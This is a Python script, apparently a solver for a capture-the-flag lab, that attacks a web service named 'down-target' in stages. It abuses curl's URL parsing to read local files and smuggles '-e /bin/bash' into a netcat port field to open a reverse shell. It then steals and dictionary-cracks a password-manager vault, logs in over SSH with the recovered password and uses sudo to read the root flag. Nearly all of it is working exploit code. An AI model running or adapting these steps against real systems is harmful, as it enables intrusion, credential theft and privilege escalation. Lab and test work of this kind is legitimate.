#!/usr/bin/env python3
"""Independent attacker: HTTP curl disclosure -> native netcat shell -> real PSWM -> SSH -> sudo."""
import html
import os
import socket
import threading
import time
import urllib.parse
import urllib.request
from pathlib import Path

import cryptocode
import paramiko

BASE=os.getenv("TARGET_URL", "http://down-target")
EXPECTED_FILE=os.environ["EXPECTED_FILE_FLAG"]
EXPECTED_WEB=os.environ["EXPECTED_WEB_FLAG"]
EXPECTED_USER=os.environ["EXPECTED_USER_FLAG"]
EXPECTED_ROOT=os.environ["EXPECTED_ROOT_FLAG"]
STAGE=os.getenv("DOWN_STAGE","integrated").lower()
if STAGE not in {"file","web","user","root","integrated"}:
    raise SystemExit("DOWN_STAGE must be file, web, user, root or integrated")
TARGET_IP=socket.gethostbyname("down-target")
with socket.socket(socket.AF_INET,socket.SOCK_DGRAM) as probe:
    probe.connect((TARGET_IP,80))
    ATTACKER_IP=probe.getsockname()[0]

def request(path="/index.php", fields=None, timeout=9):
    data=urllib.parse.urlencode(fields).encode() if fields is not None else None
    with urllib.request.urlopen(BASE+path,data=data,timeout=timeout) as r:
        return r.read().decode("utf-8",errors="replace")

assert "Is it down or just me?" in request()
assert "Only protocols http or https allowed." in request(fields={"url":"file:///etc/passwd"})
source=html.unescape(request(fields={"url":"http:// file:///proc/self/cwd/index.php"}))
assert "expertmode" in source and "FILTER_VALIDATE_IP" in source
assert "escapeshellcmd" in source
expert=request("/index.php?expertmode=tcp")
assert "Port" in expert
file_disclosure=html.unescape(request(fields={"url":"http:// file:///var/www/html/user_aeT1xa.txt"}))
assert EXPECTED_FILE in file_disclosure, "File-read Flag not accessible through native curl"
print("PASS: Stage 1 original curl file:// disclosure -> exact independent File-read Flag; hidden TCP page")
unprivileged_ssh_flag=html.unescape(request(fields={"url":"http:// file:///home/aleks/user.txt"}))
assert EXPECTED_USER not in unprivileged_ssh_flag, "SSH Flag unexpectedly readable as www-data"
if STAGE == "file":
    print("PASS: independent File Read Challenge stopped after its Flag")
    raise SystemExit(0)

server=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
server.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1)
server.bind(("0.0.0.0",45451))
server.listen(1)
server.settimeout(18)
output={"bytes":b"","error":None}

def collect():
    try:
        conn,_=server.accept()
        with conn:
            conn.settimeout(10)
            conn.sendall(b"id; cat /home/www-data/web.txt; cat /home/aleks/.local/share/pswm/pswm; echo END_DOWN\n")
            limit=time.monotonic()+9
            while time.monotonic()<limit:
                part=conn.recv(8192)
                if not part:break
                output["bytes"]+=part
                if b"END_DOWN" in output["bytes"]:break
    except Exception as e:
        output["error"]=str(e)
    finally:server.close()

def trigger():
    try:request("/index.php?expertmode=tcp",{"ip":ATTACKER_IP,"port":"45451 -e /bin/bash"},timeout=13)
    except Exception:pass

thread=threading.Thread(target=collect,daemon=True)
thread.start()
threading.Thread(target=trigger,daemon=True).start()
thread.join(19)
shell=output["bytes"].decode("utf-8",errors="replace")
assert "uid=33(www-data)" in shell and EXPECTED_WEB in shell,(output["error"],shell[:1000])
print("PASS: Stage 2 actual netcat argument injection -> www-data -> independent Web Shell Flag")
if STAGE == "web":
    print("PASS: independent TCP Diagnostics Challenge stopped after cumulative File Read + Web Execution Flags")
    raise SystemExit(0)

# Read from the filesystem, not a synthetic API or fixture.
vault=html.unescape(request(fields={"url":"http:// file:///home/aleks/.local/share/pswm/pswm"}))
import re
match=re.search(r"([A-Za-z0-9+/=]+\*[A-Za-z0-9+/=]+\*[A-Za-z0-9+/=]+\*[A-Za-z0-9+/=]+)",vault)
assert match,"Genuine PSWM encrypted blob not found"
cipher=match.group(1)
assert cipher.count("*")==3
master=None
plaintext=None
wordlist=Path("/app/password-candidates.txt")
assert wordlist.is_file() and wordlist.stat().st_size > 0, "PSWM test dictionary is missing"
attempts=0
for guess in wordlist.read_text(encoding="utf-8").splitlines():
    guess=guess.strip()
    if not guess:
        continue
    attempts += 1
    text=cryptocode.decrypt(cipher,guess)
    if text:
        master,plaintext=guess,text
        break
assert master and plaintext and "aleks@down" in plaintext, f"PSWM dictionary failed after {attempts} candidates"
entry=[line.split("\t") for line in plaintext.splitlines() if line.startswith("aleks@down\t")]
assert len(entry)==1 and len(entry[0])==3 and entry[0][1]=="aleks",repr(plaintext)
password=entry[0][2]
print(f"PASS: offline cryptocode PSWM dictionary recovery after {attempts} candidates")

ssh=paramiko.SSHClient()
ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
ssh.connect("down-target",port=22,username="aleks",password=password,timeout=15,
            look_for_keys=False,allow_agent=False,auth_timeout=12)
def ssh_run(command):
    stdin,stdout,stderr=ssh.exec_command(command,timeout=15)
    content=stdout.read().decode(errors="replace")
    status=stdout.channel.recv_exit_status()
    return status,content

status,identity=ssh_run("id -un")
assert status==0 and identity.strip()=="aleks"
status,ssh_flag=ssh_run("cat /home/aleks/user.txt")
assert status==0 and EXPECTED_USER in ssh_flag, "Real aleks SSH user cannot retrieve protected User Flag"
print("PASS: Stage 3 PSWM password recovery -> real SSH aleks -> independent SSH User Flag")
if STAGE == "user":
    ssh.close()
    print("PASS: independent Credential Recovery Challenge stopped after cumulative File Read + Web Execution + User Flags")
    raise SystemExit(0)
status,forbidden=ssh_run("cat /root/root.txt")
assert status!=0,"Unprivileged SSH account can read root Flag"
stdin,stdout,stderr=ssh.exec_command("sudo -S -p '' /bin/sh -c 'id -u; cat /root/root.txt'",get_pty=True,timeout=15)
stdin.write(password+"\n")
stdin.flush()
escalated=stdout.read().decode(errors="replace")
assert stdout.channel.recv_exit_status()==0,escalated
assert "0" in escalated.splitlines() and EXPECTED_ROOT in escalated,escalated
ssh.close()
print("PASS: Stage 4 original sudo with password -> UID 0 -> independent Root Flag")
print(f"PASS: independent {STAGE} Challenge completed its cumulative Flag path")
